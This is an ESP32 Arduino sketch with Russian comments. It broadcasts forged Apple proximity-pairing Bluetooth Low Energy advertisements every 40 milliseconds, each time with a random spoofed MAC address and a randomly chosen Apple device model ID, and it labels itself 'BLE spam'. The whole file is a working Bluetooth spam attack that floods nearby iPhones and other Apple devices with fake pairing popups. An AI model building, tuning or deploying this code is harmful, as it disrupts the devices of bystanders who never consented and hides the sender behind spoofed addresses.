#include <NimBLEDevice.h>

const uint8_t APPLE_MODELS[][2] = {
  {0x02,0xe6},{0x0a,0x20},{0x0e,0x20},{0x0a,0x07},{0x0c,0x0e},{0x07,0x2f},
  {0x05,0x0a},{0x06,0x0d},{0x06,0x09},{0x05,0x09},{0x05,0x06},{0x03,0x02},
};

void advertiseApple() {
  // 1. Случайный MAC
  uint8_t addr[6];
  esp_fill_random(addr, 6);
  addr[5] |= 0xC0; // static random address
  
  // В NimBLE 1.x для установки адреса используется объект NimBLEAddress
  // или метод setOwnAddr с массивом uint8_t*. Если массив не работает, 
  // попробуйте вариант с NimBLEAddress.
  NimBLEDevice::setOwnAddr(addr); 
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);

  // 2. Собрать пакет Apple
  NimBLEAdvertisementData data;
  const uint8_t* model = APPLE_MODELS[random(sizeof(APPLE_MODELS) / 2)];
  uint8_t p[31];
  int i = 0;
  p[i++] = 0x1e;            // длина
  p[i++] = 0xff;            // manufacturer specific
  p[i++] = 0x4c; p[i++] = 0x00; // Apple
  p[i++] = 0x07;            // proximity pairing
  p[i++] = 0x19;            // payload length
  p[i++] = 0x07;
  p[i++] = model[0]; p[i++] = model[1];
  p[i++] = 0x55;            // status
  while (i < 31) p[i++] = random(256);
  
  // В NimBLE 1.x addData принимает char*, поэтому приводим тип
  data.addData((char*)p, 31);

  // 3. Отправить
  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  pAdv->stop();
  pAdv->setAdvertisementData(data);
  pAdv->start();
}

void setup() {
  Serial.begin(115200);
  NimBLEDevice::init("");
  Serial.println("BLE spam started");
}

void loop() {
  advertiseApple();
  delay(40); // пауза между пакетами
}
